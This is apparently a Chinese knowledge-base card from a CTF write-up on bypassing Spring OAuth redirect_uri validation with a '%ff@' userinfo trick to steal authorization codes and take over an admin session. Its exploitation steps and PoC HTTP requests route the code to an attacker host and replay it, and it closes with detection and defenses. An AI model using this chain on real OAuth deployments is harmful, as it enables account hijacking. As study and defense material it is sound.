---
id: web-generic-oauth-redirect-uri-percent-ff-userinfo-host-bypass
title: Spring OAuth redirect_uri 白名单 %ff@ 解析歧义绕过：Host 头对齐后劫持授权码登录管理员
type: scenario
domain: web
path: web/generic/oauth
technique: oauth-redirect-uri-percent-ff-userinfo-bypass
tags:
- oauth
- redirect-uri
- url-parser
- authorization-code
- account-takeover
- spring
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V876
  verified_at: '2026-11-16T21:29:50+08:00'
  notes: 已对照原文及18图核对：redirect_uri=%ff@→302 Location中%ff变?→浏览器解析attacker为主机，nc收到?code=；修正Host语义：是重放code的回调请求Host须为注册回调主机39.105.175.150:30003（img11正常302+JSESSIONID；img12 Host为attacker@host形态→500），authorize请求Host应为IdP 30002（img09），原卡误写30003。code一次性；dedup最高候选为无校验基础链，非同链；未复现
url: /docs/web/generic/oauth/web-generic-oauth-redirect-uri-percent-ff-userinfo-host-bypass/
draft: false
kb_aliases:
- redirect_uri %ff 绕过
- OAuth userinfo 解析歧义
- Make Redirection Evil Again
- Spring OAuth 授权码劫持
- redirect_uri Host 头对齐
---

## 一句话结论

Spring OAuth 对 `redirect_uri` 按 scheme/host/path/port 与注册值比对时，可在 userinfo 中放入非法百分号编码 `%ff`：IdP 在拼接 302 `Location` 时解码失败把 `%ff` 变成 `?`，生成 `http://attacker?@allowed-host/callback?code=...`，而浏览器把 `attacker` 当主机、`@allowed-host/...` 当路径与查询，授权码被送到攻击者；攻击者再在注册回调主机上重放该一次性 code（该回调请求的 `Host` 头须为注册回调主机，写成 `attacker@host` 形态会 500），换取绑定账号（管理员）的 `JSESSIONID`。

## 原理

- **校验逻辑**：Spring OAuth 的 redirect_uri 校验（如 `checkRedirectUrl`）把传入值与注册的 redirect_uri 做 scheme、host、path、port 四段比较，看似严格；弱点在于比较前的 URL 解析与后续拼 `Location` 时的字符串处理不一致。
- **`%ff` 解析歧义**：`%ff` 不是合法的 UTF-8/百分号编码。按 BlackHat 2019《Make Redirection Evil Again》的描述，IdP 的 URL Validator 在解码阶段遇到 `%ff` 报错，把该位置的字符替换为 `?`；于是 `http://attacker%ff@allowed-host/callback` 生成的 `Location` 变成 `http://attacker?@allowed-host/callback`。浏览器（WHATWG URL）解析时 `?` 前是主机 `attacker`，`@allowed-host/callback` 只是路径与查询的一部分，请求发往攻击者。
- **Host 头对齐**：拿到 code 后在注册回调主机（原文 `39.105.175.150:30003`）重放 `GET /zwo/callback?code=...` 时，请求的 `Host` 头必须是注册回调主机；原文把带 userinfo 的恶意主机形态（`...@39.105.175.150:30003`）用作 Host 时，业务站返回 500 Whitelabel Error（原文称「必须把 host 设置成 redirect_url 的值」才能正常 302）。
- **授权码劫持**：code 是一次性授权凭证，由 OAuth 服务端发给"用户浏览器"。由于 302 被导向攻击者服务器，攻击者直接收到 `?code=...`；随后在合法回调 `/zwo/callback?code=...` 重放该 code，回调完成 code 兑换并 `Set-Cookie: JSESSIONID=...`，攻击者即获得该 IdP 身份所绑定用户（原文为管理员）的会话。
- **前置绑定关系**：目标为双应用 OAuth 绑定结构（30002 为 IdP、30003 为业务站，业务站在 `/bind` 把 IdP 账号与本地账号绑定）。受害 bot 的 IdP 账号已绑定管理员本地账号，因此 code 兑换直接落到管理员。

## 触发条件

- OAuth 服务端（如 Spring Security OAuth）对 redirect_uri 做多项比较但未拒绝非法百分号编码/未严格按 RFC 3986 解析；
- 攻击者知道或能获取注册的 redirect_uri（正常授权流程抓包即可）；
- 受害者（bot/管理员）的 IdP 会话处于登录态并会访问攻击者提供的授权 URL；
- 授权码兑换不绑定发起授权的浏览器会话（无 PKCE/state/sender-constrained），允许攻击者重放 code；
- 攻击者可监听自己的服务器获取 code。

## 利用步骤

1. 走一遍正常授权流程，抓取 `GET /oauth/authorize?response_type=code&client_id=<id>&redirect_uri=http://<idp>/<业务域名>/zwo/callback`，记录 client_id、注册回调域名与 Host。
2. 构造恶意 redirect_uri：`http://<攻击者IP>%ff@<注册回调主机>/zwo/callback`，authorize 请求发往 IdP（Host 为 IdP 主机，原文 `39.105.175.150:30002`）。
3. 把授权 URL 投递给已登录的受害者（原文通过业务站的"提交bugs"bot），或用受害者会话请求；服务端返回 302，`Location: http://<攻击者IP>?@<注册主机>/zwo/callback?code=...`。
4. 攻击者服务器（如 `nc -lvp 80`）收到下载请求，URL 中带 `code=...`；记录该一次性 code。
5. 在攻击者浏览器访问合法回调：`GET /zwo/callback?code=<code>`（Host 为注册回调主机 `39.105.175.150:30003`），响应 `302 Location: http://39.105.175.150:30003/bind` 并 `Set-Cookie: JSESSIONID=...`。
6. 用该 JSESSIONID 访问业务站后台，确认身份为管理员（个人资料页显示 admin/IdP 用户名等），完成账号接管。

## PoC

```http
GET /oauth/authorize?response_type=code&client_id=62608e08adc29a8d6dbc9754e659f125&redirect_uri=http://<attacker_ip>%ff@39.105.175.150:30003/zwo/callback HTTP/1.1
Host: 39.105.175.150:30002
Cookie: JSESSIONID=<受害者 IdP 会话>
```

```http
HTTP/1.1 302
Location: http://<attacker_ip>?@39.105.175.150:30003/zwo/callback?code=<CODE>
```

```text
# 攻击者服务器收到（原文 nc -lvp 80）：
GET /?@39.105.175.150:30003/zwo/callback?code=... HTTP/1.1
```

```http
GET /zwo/callback?code=<CODE> HTTP/1.1
Host: 39.105.175.150:30003
```

```http
HTTP/1.1 302
Set-Cookie: JSESSIONID=<管理员会话>; Path=/; HttpOnly
Location: http://39.105.175.150:30003/bind
```

说明：`%ff@` 与 Host 对齐细节来自原文截图与 BlackHat 2019 的 URL 解析歧义；占位符需按目标替换，未在本机复现。

## 变体与关联

- **任意 redirect_uri 基础链**：若 redirect_uri 完全无校验则无需 `%ff`，直接指向攻击者即可，见 [[web-generic-oauth-arbitrary-redirect-uri-code-theft]]。
- **URL 解析歧义家族**：`@`、反斜杠、`?/#`、编码分隔符等通用绕过见 [[web-generic-open-redirect-url-parser-confusion-bypass]]；本卡是其在 OAuth 服务端 redirect_uri 校验中的 `%ff` 变体。
- **绑定/CSRF 关联**：OAuth 账号绑定缺 state 的 CSRF 接管见 [[web-generic-oauth-missing-state-account-link-csrf-takeover]]。
- **后续利用**：拿到管理员后可访问客户端信息接口，原文在此处另有 `client_id` SQL 注入（见 [[web-generic-sqli-spring-oauth-show-client-client-id-stacked-token]]）。
- **边界**：服务端拒绝非法百分号编码或按 WHATWG 解析后再比对（而非字符串/旧解析器拼接）、强制 PKCE 将 code 绑定到发起者、code 短时效且只能兑换一次时失效。

## 检测与防御

- **检测**：authorize 请求中出现 `%ff` 等非法百分号编码、userinfo 形态的 `@`、异常的 Host 头与注册回调域不一致；同一 code 在短时间内被不同 IP/会话兑换；攻击者 IP 收到带 code 的请求。
- **防御**：redirect_uri 必须与注册值做严格字符串相等比较（不做解码后再比较），并在解析前拒绝非法百分号编码；`Location` 由服务端注册值生成而非用户输入拼接；启用 PKCE 与 state，并把 code 绑定到发起授权的会话；code 一次性且短时效。
